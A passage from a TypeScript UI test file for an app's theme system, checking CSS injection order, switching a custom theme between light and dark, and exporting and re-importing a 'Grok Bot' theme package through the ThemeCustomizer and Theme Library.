  assert.ok(pkgStyleEl.textContent?.includes("letter-spacing: 0.015em"));
  assert.ok(userStyleEl.textContent?.includes("padding-inline: 14px"));
  // Package CSS tag is mounted before user Custom CSS tag so user overrides win the cascade.
  assert.ok(Boolean(pkgStyleEl.compareDocumentPosition(userStyleEl) & Node.DOCUMENT_POSITION_FOLLOWING));

  // Switching appearance to light adapts the same installed custom theme live!
  const customLight = applyThemePreferences(
    {
      ...DEFAULT_THEME_PREFERENCES,
      themeSource: "custom",
      activeThemeId: parsed.theme.id,
      appearance: "light",
      importedThemes: [parsed.theme],
    },
    { systemDark: true },
  );
  assert.equal(customLight.dark, false);
  assert.equal(rootEl.style.getPropertyValue("--bg-app"), "#fcfcfc");
  assert.equal(rootEl.style.getPropertyValue("--bg-sidebar"), "#f5f5f5");
  assert.equal(customLight.shikiTheme?.type, "light");

  // 3. ThemeCustomizer UI: select Grok Bot, export JSON, and re-import as an adaptive custom theme.
  let latestPrefs = null as typeof DEFAULT_THEME_PREFERENCES | null;
  await act(async () => {
    root.render(
      h(ThemeCustomizer, {
        accent: "bot",
        onAccentChange: () => {},
        onChange: (next: typeof DEFAULT_THEME_PREFERENCES) => {
          latestPrefs = next;
        },
      }),
    );
  });
  const pane = document.querySelector('[data-testid="theme-customizer"]')!;
  const colorSelect = pane.querySelector<HTMLSelectElement>('select[aria-label="Color theme"]')!;
  await act(async () => {
    colorSelect.value = "palette:grokbot";
    colorSelect.dispatchEvent(new window.Event("change", { bubbles: true }));
  });
  assert.equal(latestPrefs?.activeThemeId, "grokbot");
  assert.equal(document.documentElement.dataset.palette, "grokbot");
  assert.equal(document.documentElement.dataset.uiStyle, "grokbot");

  // Export JSON modal contains the full adaptive Grok Bot package.
  const exportBtn = [...pane.querySelectorAll("button")].find((b) => b.textContent?.trim() === "Export JSON…")!;
  await act(async () => exportBtn.click());
  const exportArea = document.querySelector<HTMLTextAreaElement>('[data-bot-modal] textarea')!;
  const exportedFromUi = exportArea.value;
  assert.ok(exportedFromUi.includes('"format": "threebot-theme"'));
  assert.ok(exportedFromUi.includes('"uiStyle": "grokbot"'));
  await act(async () => document.querySelector<HTMLButtonElement>('[data-bot-modal] [aria-label="Close"]')!.click());

  // Import that exported Threebot Theme Pack via the Theme Library file tab.
  const browse = [...pane.querySelectorAll("button")].find((b) => b.textContent?.trim() === "Browse or import themes…")!;
  await act(async () => browse.click());
  const library = document.querySelector<HTMLElement>("[data-bot-modal]")!;
  const fileTab = [...library.querySelectorAll<HTMLButtonElement>('[role="tab"]')].find((tab) => tab.textContent === "VS Code file")!;
  await act(async () => fileTab.click());
  const jsonArea = library.querySelector<HTMLTextAreaElement>('[aria-label="Or paste the theme’s JSON"]')!;
  await setInputValue(jsonArea, exportedFromUi);
  const importBtn = [...library.querySelectorAll("button")].find((b) => b.textContent?.trim() === "Import")!;
  await act(async () => importBtn.click());
  assert.equal(latestPrefs?.themeSource, "custom");
  assert.equal(latestPrefs?.activeThemeId, "custom:grokbot-sand");
  assert.equal(document.documentElement.dataset.uiStyle, "grokbot");

  // Export helper works for built-in palettes too.
  const exportedBuiltIn = exportActiveThemePackage({ ...DEFAULT_THEME_PREFERENCES, activeThemeId: "grokbot" });
  assert.equal(exportedBuiltIn.uiStyle, "grokbot");
  assert.ok(exportedBuiltIn.modes?.light && exportedBuiltIn.modes?.dark);
});
